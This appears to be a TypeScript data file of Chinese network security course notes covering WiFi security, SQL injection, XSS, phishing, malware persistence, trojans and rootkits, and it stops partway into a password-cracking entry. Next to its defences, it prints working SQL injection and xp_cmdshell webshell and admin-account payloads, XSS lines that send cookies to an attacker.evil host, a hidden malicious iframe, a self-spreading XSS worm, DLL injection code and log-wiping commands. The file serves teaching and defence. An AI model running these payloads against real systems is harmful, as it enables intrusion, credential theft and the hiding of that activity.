  // ==================== 第9章：无线网络与移动安全 (m9) ====================
  {
    id: 'kp46',
    module: 'm9',
    level: '理解',
    title: 'IEEE 802 无线标准体系、802.11 架构（CSMA/CA）与卫星通信',
    summary:
      '802.11（WiFi）定义了无线局域网物理层与 MAC 层规范，因无线介质无法边发边听碰撞而采用 CSMA/CA，终端接入历经四个标准步骤。',
    details: [
      'IEEE 802 与 ITU 阵营：**802.11**（WLAN/WiFi，~100m）、**802.15**（WPAN，含 802.15.1 蓝牙、802.15.3 UWB 55Mbps、802.15.4 ZigBee）、**802.16**（WMAN/WiMax）；ITU 为 2G/3G/4G LTE。',
      '卫星通信网：卫星电话（铱星/天通一号）、卫星广播电视、定位导航（北斗/GPS/GLONASS/伽利略）、星际互联网、业余无线电卫星（UV 频段，持 A 证及以上发射，含天宫/国际空间站 SSTV）。',
      '802.11 基础：MAC 层 **CSMA/CA**；模式 `Infrastructure` / `Ad hoc`；标识 **SSID**（网络名）与 **BSSID**（AP 的 MAC）；接入四步：**信道扫描 → 认证 → 关联 → DHCP**。',
    ],
    examTip:
      '高频概念区分：SSID 是人类可读 WiFi 名称，BSSID 是 AP 设备物理 MAC 地址；802.11 用 CSMA/CA，不是 CSMA/CD！',
  },
  {
    id: 'kp47',
    module: 'm9',
    level: '理解',
    title: '802.11 四大安全弱点与威胁及无线踩点技术',
    summary:
      '无线电波在开放空间广播传播且无物理边界，导致 802.11 天然面临窃听、注入、信道干扰与身份假冒四大威胁，攻击往往始于带定位的无线踩点侦察。',
    details: [
      '三大底层弱点：广播网络无物理边界、共享无线电介质、难以物理溯源。',
      '四大安全威胁：① **窃听**；② **注入**；③ **信道抢占/干扰**；④ **身份假冒**。',
      '无线踩点（WarWalking/WarCycling/WarDriving）：装备含定向/全向天线（dBm、SMA/RP-SMA/MMCX 接口）、支持监听与**帧注入**的网卡（**强烈推荐 Linux**，Windows 驱动不支持帧注入）及北斗/GPS 模块。软件含 Linux **Kismet**（最强，能抓隐藏 SSID）、Windows **NetStumbler**（对禁广播 SSID 无效，生成 `.ns1` 转 `.kml` 导入 Google Earth）、Cellular-Z、JiGLE。',
    ],
    examTip:
      '记住 802.11 四大威胁：“窃听、注入、信道抢占/干扰、身份假冒”；Linux 网卡支持帧注入，Windows 通常不支持！',
  },
  {
    id: 'kp48',
    module: 'm9',
    level: '辨析',
    title: 'WiFi 加密体制对比（开放/WEP/WPA/WPA2/WPA3）与弱防护局限',
    summary:
      'WiFi 安全历经“开放无加密 → WEP → WPA（TKIP）→ WPA2（802.11i AES/CCMP）→ WPA3（SAE）”演进，仅靠 MAC 过滤或隐藏 SSID 均无法提供可靠防护。',
    details: [
      '五级加密体制：开放网络（全明文）；WEP（RC4 + 24 位明文 IV + CRC32，秒破）；WPA（TKIP = RC4 + 动态重密钥，2008 Tews-Beck / 2009 Halvorsen 证实可注包）；WPA2（802.11i **AES/CCMP**，分 PSK 与 802.1X/RADIUS 企业版，但旧端受 KRACK 影响）；WPA3（SAE 蜻蜓握手抗离线字典爆破）。',
      '弱防护局限：① **MAC 地址过滤**：帧头 MAC 全程明文，嗅探合法 MAC 伪造即可绕过；② **禁止 SSID 广播**：仅停发 Beacon 名称，合法端重连/Probe 仍会暴露真实 SSID。',
    ],
    examTip:
      '重点辨析：WPA 用 TKIP，WPA2 用 802.11i（AES/CCMP）；个人用户须设强口令，企业用户应部署 **802.1X + RADIUS** 并缩小物理覆盖范围！',
  },
  {
    id: 'kp49',
    module: 'm9',
    level: '分析',
    title: 'WEP 缺陷、FMS/KoreK/PTW 破解推导与 Aircrack-ng 三场景实战命令',
    summary:
      'WEP 静态密钥、24 位短 IV 必重复与明文 SNAP 首字节恒定 `0xAA`，使攻击者借助 ARP 重放激发流量即可高效还原密钥；Aircrack-ng 完整支撑三种场景破解。',
    details: [
      'WEP 破解突破口：24 位 IV 空间仅 $$2^{24} = 16{,}777{,}216$$；802.11 SNAP 标头首字节恒定 **`0xAA`**，`Keystream[0] = Cipher[0] XOR 0xAA`。50% 概率所需包量：**FMS（2001，600 万 IV）→ KoreK（2004，70 万 IV）→ PTW（2007，4 万完整报文）**（另有改进 FMS 方法约 2.42 万报文）。',
      'Aircrack-ng 七大组件：`airmon-ng`（监听）、`airodump-ng`（抓包）、`aireplay-ng`（注入）、`aircrack-ng`（破解）、`airdecap-ng`（解密）、`packetforge-ng`（造包）、`airtun-ng`（虚拟隧道）。',
      '`aireplay-ng` 六种模式：`-0` Deauth、`-1` FakeAuth、`-2` Interactive、`-3` ARP-request 重放、`-4` ChopChop、`-5` Fragment。',
    ],
    formula: '$$\\text{IV 空间} = 2^{24} = 16{,}777{,}216 \\quad ; \\quad \\text{Keystream}_0 = \\text{Cipher}_0 \\oplus \\texttt{0xAA}$$',
    examTip:
      '必记数字：WEP IV 为 24 位；SNAP 首字节 `0xAA`；FMS 600 万 → KoreK 70 万 → PTW 4 万；`aireplay-ng -0` Deauth、`-1` FakeAuth、`-3` ARP 重放！',
  },
  {
    id: 'kp50',
    module: 'm9',
    level: '理解',
    title: '移动终端/Android Manifest 权限、IoT 恶意代码与移动蜜罐检测框架',
    summary:
      '移动终端（MT，不含笔记本）算力与电储能受限且多空中接口并存；IoT 设备常存弱口令顽疾，衍生出 WinMobile、Android、iOS 与 IoT 跨平台威胁生态。',
    details: [
      '四大平台典型恶意代码：① **WinMobile**：Skulls、Cardtrap、Commwarrior；② **Android**：O 泡果奶（2020.10.13 群传播）、**xHelper**（NDK 原生层 + **Dirty COW CVE-2016-5195** 提权保活杀不死）；③ **iOS**：**XcodeGhost**（供应链/水坑攻击，Top 5000 中 76 款感染、超 1 亿人，C&C 存在 MITM）；④ **IoT**：2020 年全球捕获 18 万+ 样本，**Mirai** 僵尸网络占绝大多数。',
      'Android 权限分析：恶意 APK 往往在 `AndroidManifest.xml` 中过度申请 `READ_SMS`、`SEND_SMS`、`READ_CONTACTS`、`RECORD_AUDIO`、`RECEIVE_BOOT_COMPLETED`、`REQUEST_INSTALL_PACKAGES` 等高危权限。',
      '教育部移动蜜罐检测框架：现场收集（高低交互移动蜜罐）→ 分析中心（动静结合分析、特征码自动提取、模型检验行为特征识别）→ 移动终端检测（高效多模式特征码匹配 + **API Hooking** 行为监测）。',
    ],
    examTip:
      '案例精确对应：xHelper = Android Native + Dirty COW（CVE-2016-5195）；XcodeGhost = iOS 供应链/水坑攻击；Mirai = IoT 僵尸网络。',
  },
];

/** 第 5–9 章（kp24–kp50）知识点深度精讲（全面补全课件源码、命令、Payload 与防御落地） */
export const DETAILED_LECTURES_PART2: Record<string, DetailedLecture> = {
  kp24: {
    sections: [
      [
        '1. B/S 与 MVC 三层架构及 HTTP/HTTPS 报文对照',
        '现代 Web 应用按 MVC 划分为**表示层（HTML/CSS/JS）**、**业务逻辑层（ASP/PHP/JSP/Java）**与**数据访问层（MySQL/SQL Server）**。HTTP（TCP 80）为无状态明文协议，HTTPS（TCP 443）在其下叠加 SSL/TLS 加密认证：\n```http\nGET /article.php?id=12 HTTP/1.1\nHost: campus.example.edu.cn\nUser-Agent: Mozilla/5.0\nCookie: PHPSESSID=a8f91c2d3e4b5f\n\nHTTP/1.1 200 OK\nContent-Type: text/html; charset=utf-8\nSet-Cookie: PHPSESSID=a8f91c2d3e4b5f; HttpOnly; Secure\n```',
      ],
      [
        '2. Web 五层攻击路线与早期 IIS 源码泄露案例',
        'Web 渗透五阶段：信息收集（手工审查/站点镜像/Google Hacking）→ 漏洞探测 → 攻击 Web 服务器软件（如早期 **IIS 附加 `+.htr` 或 NTFS 备用数据流 `::$DATA`** 直接下载 ASP 源代码）→ 攻击 Web 应用（SQLi/XSS/CSRF/上传/命令注入）→ 攻击 Web 数据内容（拖库/篡改/挂马）。\n```text\n# 早期 IIS 解析漏洞示例（请求服务器软件层缺陷泄露后台脚本源码）\nGET /login.asp::$DATA HTTP/1.1\nGET /login.asp+.htr   HTTP/1.1\n```',
      ],
    ],
    example:
      '【架构定位】部署了 HTTPS 后，仅能保障“浏览器 ↔ Web 服务器”网络链路的机密性与完整性，**完全无法防御**应用层与数据层的 SQL 注入、XSS 和 CSRF！',
  },
  kp25: {
    sections: [
      [
        '1. 课件 `login.asp` 真实源码与 SQL 注入成因',
        '课件第五章（2）经典“黄蓉的诡计”演示了未做转义与参数化的 `login.asp` 动态拼接代码：\n```text\n<% \' 课件 login.asp 漏洞核心代码（VBScript 动态字符串拼接）\n  uName = Request.Form("username")\n  uPass = Request.Form("passwd")\n  sql = "SELECT * FROM accounts WHERE username = \'" & uName & "\' AND passwd = \'" & uPass & "\'"\n  Set rs = conn.Execute(sql)\n%>\n```\n当攻击者在用户名框输入 `huangrong\' OR \'1\'=\'1` 并配合注释或真值闭合后，后台实际执行：\n```sql\n-- 1. 认证绕过（\'1\'=\'1\' 恒真，直接登录）\nSELECT * FROM accounts WHERE username = \'huangrong\' OR \'1\'=\'1\' AND passwd = \'xxx\'\n\n-- 2. 堆叠注入删表（分号截断原句，执行第二条危险 SQL）\nSELECT * FROM userinfo WHERE id = 1; DROP TABLE accounts;--\n```',
      ],
      [
        '2. 五类常见 SQL 注入完整 Payload 实战对照',
        '除登录绕过外，实战 SQL 注入涵盖五大分支：\n```sql\n-- ① 联合查询注入（UNION SELECT 直接回显敏感列，须列数对齐）\n?id=-1 UNION SELECT 1, username, password FROM users --\n\n-- ② 布尔盲注（无回显但页面真假有差异，二分法猜解字符 ASCII）\n?id=1 AND ascii(substring(user(), 1, 1)) > 97 --\n\n-- ③ 时间盲注（真假页面完全一致时，通过响应延时判断条件真假）\n?id=1\' AND IF(ascii(substr(database(),1,1))=115, SLEEP(5), 0) --   /* MySQL */\n?id=1\'; IF (1=1) WAITFOR DELAY \'0:0:5\' --                          /* SQL Server */\n\n-- ④ 报错注入（利用 XPath 解析异常在报错信息中直接带出库版本）\n?id=1\' AND extractvalue(1, concat(0x7e, version())) --\n\n-- ⑤ 堆叠注入（驱动允许多语句时直接建表/删表/写数据）\n?id=1; INSERT INTO admins(user, pass) VALUES(\'hacker\', \'123456\'); --\n```',
      ],
    ],
    example:
      '【语句改写演练】若后台 SQL 为 `SELECT * FROM accounts WHERE username = \'$u\' AND passwd = \'$p\'`，输入 `$u = admin\' -- `（SQL Server/MySQL `-- ` 后注意留空格）可注释掉密码校验条件直接登录管理员账号。',
  },
  kp26: {
    sections: [
      [
        '1. SQL 注入五步攻陷全链路与 `bcp` / `xp_cmdshell` / `sqlmap` 命令',
        '```sql\n-- 第 1 步：发现注入点（整型 vs 字符型对比）\n?id=1\'                  -- 触发语法报错\n?id=1 and 1=1           -- 正常返回\n?id=1 and 1=2           -- 返回空白/异常\n\n-- 第 2 步：判断后台数据库类型（特有系统表与系统变量）\n?id=1 and (select count(*) from msysobjects) > 0   -- ACCESS\n?id=1 and (select count(*) from sysobjects) > 0    -- MS SQL Server (变量: db_name())\n?id=1 and (select count(*) from mysql.user) > 0    -- MySQL (变量: basedir)\n\n-- 第 3 步：二分法猜解长度与逐字符 ASCII 值\n?id=1 and (select len(passwd) from admin) = 16\n?id=1 and ascii(substring((select top 1 passwd from admin), 1, 1)) > 64\n\n-- 第 4/5 步：SQL Server bcp 导出 ASP 后门与 xp_cmdshell 本地提权（sa 权限下）\n; exec master..xp_cmdshell \'bcp "select \'\'<%eval request(\"cmd\")%>\'\'" queryout C:\\inetpub\\wwwroot\\x.asp -c -S. -Usa -P\'; --\n; exec master..xp_cmdshell \'net user hacker P@ss123 /add && net localgroup administrators hacker /add\'; --\n```\n```bash\n# 自动化工具 SQLMap 经典扫描与拖库命令\nsqlmap -u "http://target.example/news.php?id=1" --dbs\nsqlmap -u "http://target.example/news.php?id=1" -D webdb -T users -C user,pass --dump\n```',
      ],
      [
        '2. 根治方案：Java JDBC `PreparedStatement` 参数化防御对比代码',
        '仅过滤单引号无法阻止整型注入！根治 SQL 注入必须坚持**代码与数据分离**：\n```java\n// ❌ 危险做法：动态字符串拼接，直接被 \' OR \'1\'=\'1 绕过认证\nString sql = "SELECT id FROM users WHERE username = \'" + userInput + "\' AND passwd = \'" + pwdInput + "\'";\nStatement stmt = conn.createStatement();\nResultSet rs = stmt.executeQuery(sql);\n\n// ✅ 安全做法：JDBC PreparedStatement 预编译参数化查询（语法树已固化）\nString safeSql = "SELECT id FROM users WHERE username = ? AND passwd = ?";\nPreparedStatement pstmt = conn.prepareStatement(safeSql);\npstmt.setString(1, userInput);   // 输入永远仅作为纯字面量值绑定\npstmt.setString(2, pwdInput);\nResultSet rs = pstmt.executeQuery();\n```\n同时叠加纵深加固：① 输入白名单校验（如 PHP `filter_input()` / `filter_var()`、URLScan）；② 数据库连接采用**最小权限账号**（禁 `sa`/`root`）；③ 禁明文存口令；④ 隐藏详细 SQL 报错回显。',
      ],
    ],
    example:
      '【高频问答】为什么仅过滤单引号不足以彻底防御 SQL 注入？答：对于**整型参数注入**（如 `WHERE id = 1 and 1=2` 或 `1; DROP TABLE accounts`）全程不需要任何单引号，必须依赖类型强制校验与参数化预编译查询才能根治！',
  },
  kp27: {
    sections: [
      [
        '1. XSS “同源异靶”对比与三种类型 PoC 代码',
        '**XSS** 与 SQL 注入同源于“输入未充分净化”，但 SQLi 打击 **Web 服务器/数据库**，XSS 借受信任网站打击**其他访问者浏览器**。三类 XSS 典型 PoC 对照：\n```html\n<!-- ① 反射型 XSS：脚本随 URL 参数传入，服务器原样拼入 HTML 单次反射 -->\n<!-- 诱骗 URL: https://site.example/search?q=<script>alert(document.domain)</script> -->\n<div>您搜索的关键词：<!-- 服务端未转义 --> <script>alert(document.domain)</script></div>\n\n<!-- ② 存储型 XSS：脚本提交至留言板/论坛后写入 DB，所有访客加载即中招 -->\n<textarea name="comment"><script>alert("Stored XSS")</script></textarea>\n\n<!-- ③ DOM-based XSS：服务端响应完全正常，前端 JS 本地操作 DOM 触发 -->\n<!-- 诱骗 URL: https://site.example/page.html#<img src=x onerror=alert(1)> -->\n<div id="msg"></div>\n<script>\n  // ❌ 危险：直接用 innerHTML 写入不可信 location.hash\n  document.getElementById("msg").innerHTML = decodeURIComponent(location.hash.slice(1));\n  // ✅ 安全修复：改用纯文本 API -> textContent\n  // document.getElementById("msg").textContent = decodeURIComponent(location.hash.slice(1));\n</script>\n```',
      ],
      [
        '2. 三类 XSS 差异总结',
        '从落库与触发路径区分：**存储型 XSS**（入库、无需逐人诱骗点击、波及面最广）、**反射型 XSS**（不入库、依赖社工诱骗点击恶意链接）、**DOM-based XSS**（不经服务端拼装 HTML，由前端 JS 直接读写 URL/Hash 并调用危险 DOM Sink 触发）。',
      ],
    ],
    example:
      '【判断训练】某 SPA 前端页面把 `location.search` 中的 `?name=` 参数直接传给 `document.write()`，后端 API 仅返回纯 JSON 且不做 HTML 渲染。这属于 **DOM-based XSS**。',
  },
  kp28: {
    sections: [
      [
        '1. Cookie 窃取、隐藏挂马与 AJAX XSS 蠕虫完整 PoC',
        '一旦恶意 JS 在目标同源上下文运行，即可盗取凭证甚至自我繁殖（复现课件第五章载荷）：\n```html\n<!-- ① 窃取会话 Cookie（重定向或动态 img 外带） -->\n<script>\n  document.location = "http://attacker.evil/getcookie.php?c=" + encodeURIComponent(document.cookie);\n</script>\n<script>new Image().src = "http://attacker.evil/steal?sid=" + document.cookie;</script>\n\n<!-- ② 网页隐蔽挂马（零宽高 iframe 静默加载网马页） -->\n<iframe src="http://malware.evil/exploit.html" height="0" width="0" style="display:none"></iframe>\n```\n```js\n// ③ AJAX XSS 蠕虫：受害者看帖时自动携带其 Cookie 发起 POST 发布含自身脚本的新帖！\nvar xhr = new XMLHttpRequest();\nxhr.open("POST", "/forum/post.php", true);\nxhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");\nvar payload = encodeURIComponent("<script src=//attacker.evil/worm.js><\\/script>");\nxhr.send("title=Hello&content=" + payload);\n```',
      ],
      [
        '2. 前后端防御代码：`HTMLEncode()` + `HttpOnly` + CSP 响应头',
        '```js\n// ✅ 服务端/前端输出 HTML 实体编码函数（HTMLEncode）\nfunction htmlEncode(str) {\n  return String(str)\n    .replace(/&/g, "&amp;")\n    .replace(/</g, "&lt;")\n    .replace(/>/g, "&gt;")\n    .replace(/"/g, "&quot;")\n    .replace(/\'/g, "&#x27;");\n}\n```\n```http\n# ✅ 会话 Cookie 启用 HttpOnly（阻断 JS 读 document.cookie）与 SameSite\nSet-Cookie: sid=9f8a7b6c5d; HttpOnly; Secure; SameSite=Lax; Path=/\n\n# ✅ 部署 CSP（内容安全策略）禁止内联脚本与未授权外域脚本加载\nContent-Security-Policy: default-src \'self\'; script-src \'self\'; object-src \'none\';\n```',
      ],
    ],
    example:
      '【防御深挖】`HttpOnly` 能否彻底阻止上述 AJAX XSS 蠕虫？答：**不能**。`HttpOnly` 阻止的是脚本读取 `document.cookie`，但同源 `XMLHttpRequest` 发 POST 时浏览器仍会自动附加 Cookie！根治仍须依赖服务端输出编码 `HTMLEncode()` 与 CSP 策略。',
  },
  kp29: {
    sections: [
      [
        '1. IDN 同形异义 URL（Punycode）与本地 `hosts` 劫持示例',
        'Web 钓鱼常用五类欺骗手段：IP 代替域名、形似域名（`1enovo.com` vs `lenovo.com`、`shoufan.com` vs `shoufang.com.cn`）、**IDN 同形异义攻击（RFC 3492 Punycode）**、URL 编码混淆与篡改 `hosts` 文件：\n```text\n# IDN 同形异义攻击：西里尔字母 "а"(U+0430) 与拉丁字母 "a"(U+0061) 肉眼几乎无法分辨\n视觉显示：https://www.pаypal.com/\n真实解码：https://www.xn--pypal-4ve.com/\n\n# 篡改本地 hosts 文件劫持正规域名解析（%SystemRoot%\\System32\\drivers\\etc\\hosts）\n203.0.113.88   onlinebank.example.com   # 强制导流至高仿钓鱼站\n```',
      ],
      [
        '2. 网页木马（Drive-by Download）多层跳转链与沙箱防护',
        '网马利用浏览器/插件漏洞（如 MS06-014、MS07-017 ANI 动画光标漏洞），通过被攻陷网站植入多层隐藏 `<iframe>` 静默感染：\n```html\n<!-- 第 1 层：被入侵正常门户页面被植入隐藏跳转 -->\n<iframe src="http://hub.evil/gate.html" width="0" height="0" frameborder="0"></iframe>\n<!-- 第 2 层：gate.html 探测浏览器版本并下发对应 0day/1day Exploit 释放木马 -->\n```\n防范要点：身份认证牢记强度梯队 **硬件 U 盾 > 软件证书 > 纯口令**；日常启用系统/浏览器自动更新、选用多进程沙箱浏览器并开启杀软网页实时监控。',
      ],
    ],
    example:
      '【防护排序】抵御钓鱼网站与木马窃密的身份认证强度从高到低依次为：**硬件 U 盾 > 软证书 > 纯静态口令**（硬件 U 盾私钥永不出安全芯片且须物理按键确认）。',
  },
  kp30: {
    sections: [
      [
        '1. 五大恶意代码横评与经典案例细节',
        '- **病毒（Virus）**：寄生宿主文件，通过**前附着、插入、覆盖、后附着**感染其他文件。案例：**CIH**（1998，写 MBR/改 BIOS）、**Melissa**（1999，Word 宏邮件）、**熊猫烧香**（2007，感染 PE）。\n- **蠕虫（Worm）**：无需宿主，独立主动扩散副本（邮件/P2P/IRC/网络漏洞）。案例：**ILOVEYOU**（2000，`.TXT.vbs` 全球损百亿美元）、**Code Red**（2001，攻 IIS 40 万台）、**SQL Slammer**（2003，10 分钟感 7.5 万台，覆写返回地址为 `sqlsort.dll` 的 **`0x42B0C9DC` `jmp esp`** → `EB 0E` 短跳 → `0x90` 滑行区）。\n- **木马（Trojan）**：一般不主动繁殖，伪装诱骗后开放后门远控/窃密（冰河、SubSeven、灰鸽子）。\n- **间谍软件（Spyware）**：分明确有害的恶意间谍软件（`LPT$VPN.xxx` 默认查杀）与合法厂商灰色软件（`TMAPTN.PTN` 默认关闭）。\n- **逻辑炸弹与 Rootkit/Bootkit**：条件触发破坏；深度隐藏驻留。',
      ],
      [
        '2. 恶意代码流行趋势（2021 CNCERT 数据印证）',
        '2021 上半年 CNCERT 捕获恶意样本约 2,307 万个、我国境内感染主机 446 万台。总体呈现三大趋势：① **范围**从全球爆发转向地域/行业定向；② **速度**逼近零日攻击（Zero-Day）；③ **方式**病毒、蠕虫、木马、间谍软件高度融合联动作战。',
      ],
    ],
    example:
      '【高频判断】特洛伊木马与计算机蠕虫的核心区别在于：蠕虫无需宿主即可通过网络漏洞自动复制传播自身副本，而木马一般不自我繁殖，侧重伪装潜伏与远程控制。',
  },
  kp31: {
    sections: [
      [
        '1. 恶意代码三步感染模型与强/弱传播途径',
        '感染三步：① 经特定途径进入系统 → ② 修改配置实现开机自启动 → ③ 激活载荷功能（注意：**除引导区病毒外，其他恶意代码均须获得执行机会**）。\n- **五大强传播途径**：电子邮件（HTML 脚本/附件借通讯录）、网络共享（扫描 `ADMIN$`/`IPC$`/`C$`/`D$`/`E$` 默认共享+弱口令）、P2P/网盘共享、系统与软件漏洞（MS03-026 RPC-DCOM、MS03-007 WebDAV、MS04-011 LSASS 振荡波）、移动磁盘。\n- **四大非传播进入途径**（木马/间谍软件主力）：网页挂马、与正常软件捆绑、用户直接误运行、由下载器（Downloader）释放。',
      ],
      [
        '2. 穿透表象直击五大隐性行为',
        '① **下载与后门（Downloader & Backdoor）**；② **信息收集（Stealer，SMTP 外发网银/游戏账密）**；③ **文件感染（Infector，如 $$\\texttt{PE\\_LOOKED}$$/熊猫烧香）**；④ **网络攻击（Attacker，如振荡波扫漏洞或局域网 ARP 欺骗木马瘫痪网段）**；⑤ **自身隐藏（Hide & Rootkit，设隐藏/系统/只读属性并加载 `.SYS` 驱动）**。',
      ],
    ],
    example:
      '【运维启示】内网一台未打补丁且存弱口令的主机感染共享蠕虫或 ARP 欺骗木马会瞬间殃及同网段主机，因此关闭 `ADMIN$`/`IPC$` 默认共享与定期打补丁极为关键。',
  },
  kp32: {
    sections: [
      [
        '1. Windows 注册表/配置文件/启动目录完整自启动路径清单',
        '```text\n# ① 注册表自启动项（最常见）\nHKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\{Run, RunOnce, RunServices, RunOnceEx}\nHKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\{Run, RunOnce, RunServices}\n\n# ② 文件关联劫持（双击任意 .exe / .txt 均先启动木马）\nHKCR\\exefile\\shell\\open\\command   原值: "%1" %*            恶意: virus.exe %1 %*\nHKCR\\txtfile\\shell\\open\\command   原值: notepad.exe %1     恶意: Sysexplr.exe %1\n\n# ③ 系统服务、Winlogon、AppInit_DLLs、BHO 与屏幕保护程序\nHKLM\\SYSTEM\\CurrentControlSet\\Services\\<ServiceName>\nHKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Notify\\<Key> (DllName)\nHKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs\nHKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Browser Helper Objects\nHKCU\\Control Panel\\desktop  ->  SCRNSAVE.EXE (闲置触发 .scr PE 木马)\n\n# ④ 早期系统配置文件、批处理与启动文件夹\n%windows%\\wininit.ini ([Rename]) | win.ini (load=/run=) | system.ini (Shell=Explorer.exe virus.exe)\n%windows%\\winstart.bat | autoexec.bat | StartUp / Common StartUp 目录\n```',
      ],
      [
        '2. 路径优先级劫持与三大加载形态',
        '早期 Windows 启动搜寻顺序为 `%SystemDrive%`（`C:\\`）→ `%SystemRoot%\\System32` → `%SystemRoot%`，Code Red 曾据此在 `C:\\` 与 `D:\\` 放置仿冒 `EXPLORER.EXE`；现代演变为 **DLL 搜索顺序劫持（白加黑）**。三大加载形态：独立进程/服务（`.EXE`）、注入白进程动态库（`.DLL`/`.OCX`）、内核驱动（`.SYS`）。',
      ],
    ],
    example:
      '【应急排查技巧】若发现每次双击任何 `.exe` 程序都会弹出异常窗口或死灰复燃，应第一时间核查注册表 `HKCR\\exefile\\shell\\open\\command` 是否被修改！',
  },
  kp33: {
    sections: [
      [
        '1. Mini 木马 TCP Socket 服务端 C 伪代码与冰河双进程保活',
        '课件第六章（p79）以 Mini 木马剖析传统正向监听服务端的核心 Socket 流程：\n```c\n/* 早期正向监听木马服务端核心框架（被控端监听等待控制端连入） */\nint srv = socket(AF_INET, SOCK_STREAM, 0);\nbind(srv, (struct sockaddr *)&addr, sizeof(addr));  /* 绑定本地隐蔽端口 */\nlisten(srv, 5);                                      /* 进入被动监听 */\nwhile (1) {\n    int cli = accept(srv, NULL, NULL);               /* 等待控制端连接（易被 NAT/防火墙拦） */\n    handle_remote_command(cli);                      /* 执行命令/读写文件/窃密 */\n    closesocket(cli);\n}\n```\n**冰河（Glacier）双进程互保**：`Kernel32.exe` 走 `Run`/`RunServices` 开机启动，`Sysexplr.exe` 劫持 `.txt` 打开方式；打开文本文件时 `Sysexplr.exe` 自动检查 `Kernel32.exe`，若被删则重新生成并恢复启动项。常见仿冒路径：`Svch0st.exe`、`Spo0lsv.exe`、`Kernel16.DLL`、NetBull（端口 `23444`，`checkdll.exe`）。',
      ],
      [
        '2. 反弹端口（全/半反弹）、合并端口、ICMP 与原始套接字木马',
        '为突破 NAT 与入站防火墙，木马将“监听/连接”角色反转：① **全反弹端口**：被控端主动连接控制端 TCP 80/443（缺陷：暴露控制端固定 IP）；② **半反弹端口**：控制端先向第三方肉鸡下指令，被控端连肉鸡取指令后再直连控制端（降低前期暴露）；③ **合并端口**：替换系统 DLL 复用 80/443 等合法服务端口；④ **ICMP 通信**：伪装 Ping 进程将命令藏入 ICMP 数据区，不占任何端口；⑤ **原始套接字嗅探型**：平素无端口，仅在网卡嗅探到约定暗号包后激活回连。',
      ],
    ],
    example:
      '【攻防思考】只配置“阻断一切外部主动入站连接”的防火墙为何挡不住反弹木马？答：因为反弹木马是由内网受害机**主动向外部 TCP 80/443 发起出站连接**，必须结合出站流量审计与进程白名单防御！',
  },
  kp34: {
    sections: [
      [
        '1. Windows 远程线程注入与 Linux Rootkit Hook `sys_getdents64` 伪代码',
        '```c\n/* ① Windows 远程线程注入核心四步（把恶意 DLL 注入合法白进程隐藏运行） */\nHANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);\nLPVOID pMem  = VirtualAllocEx(hProc, NULL, len, MEM_COMMIT, PAGE_READWRITE);\nWriteProcessMemory(hProc, pMem, "C:\\\\evil.dll", len, NULL);\nCreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)LoadLibraryA, pMem, 0, NULL);\n\n/* ② Linux LKM Rootkit Hook sys_getdents64 隐藏指定前缀文件伪代码 */\nasmlinkage long hooked_getdents64(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count) {\n    long ret = orig_getdents64(fd, dirp, count); /* 先调用原系统调用拿到完整目录项 */\n    /* 遍历内核返回的 dirent64 链表：若 d_name 以 "hide_" 开头则跳过并前移覆盖，缩减 ret */\n    return filter_hidden_entries(dirp, ret, "hide_");\n}\n```',
      ],
      [
        '2. Rootkit 三层分类、Hook 链辨析与痕迹擦除',
        '三层：应用级（替 `ps`/`ls`/`netstat`/`login`）、内核级（Linux LKM / 非 LKM 读写 `/dev/mem`、`/dev/kmem`）、硬件级（BIOS Bootkit）。\nHook 分类：Inline-Hook（直接修改函数入口指令跳转）、表修改型（导入/导出/虚表、Windows SSDT Hook、IDT Hook `sidt` 修改表项入口地址）、异常处理/调试寄存器 `DR` 断点。\n常用隐藏与反取证：`/proc` 隐进程、`sys_read`/`tcp4_seq_show` 隐连接、`sys_query_module`/`list_del` 摘链隐模块、`sys_ioctl`（`SIOCGIFFLAGS`）隐网卡混杂模式；擦除 `/var/log/{messages,lastlog,wtmp}`、`/var/run/utmp` 并设 `export HISTFILE=/dev/null`。',
      ],
    ],
    example:
      '【概念纠偏】通过 `sidt` 定位中断描述符表后，**改写表项中的处理函数地址**属于“表修改型 IDT Hook”；而**顺着表项修改原中断处理函数体内部机器指令跳转**则属于“Inline-Hook”！',
  },
  kp35: {
    sections: [
      [
        '1. 身份认证 4W 模型与口令核心地位',
        '身份认证确保仅授权合法主体访问资源，4W 体系涵盖：**What do you know**（口令）、**What do you have**（智能卡/微信/学生证/身份证）、**Who you are**（指纹/虹膜）、**Where you are**（消费券地域/校内 IP）。口令被称为网络安全的“The first thing and the last thing”（头等大事、最后底线）。',
      ],
      [
        '2. 口令穷举搜索空间与时间成本估算表',
        '设字符集大小 $$C$$、口令长度 $$L$$，搜索空间为 $$N = C^L$$：\n```text\n长度 L=7，纯数字 (C=10)              : 10^7  = 10,000,000（GPU 毫秒级穷举）\n长度 L=7，小写字母 (C=26)            : 26^7  ≈ 8.03 × 10^9\n长度 L=7，数字+大小写+32 符号 (C=94) : 94^7  ≈ 6.48 × 10^13（课件近似 6 × 10^13）\n长度 L=10，纯小写字母 (C=26)         : 26^10 ≈ 1.41 × 10^14（课件 WPA 示例参考）\n长度 L=12，94 字符集 (C=94)          : 94^12 ≈ 4.76 × 10^23（算力难以企及）\n```',
      ],
    ],
    example:
      '【计算对比】把 8 位纯数字口令改为 8 位“大小写字母 + 数字”（$$C = 62$$），搜索空间从 $$10^8$$ 跃升为 $$62^8 \\approx 2.18 \\times 10^{14}$$，暴力代价放大 **218 万倍**！',
  },
  kp36: {
    sections: [
      [
        '1. 彩虹表“以空间换时间”链条原理与 Python 模拟',
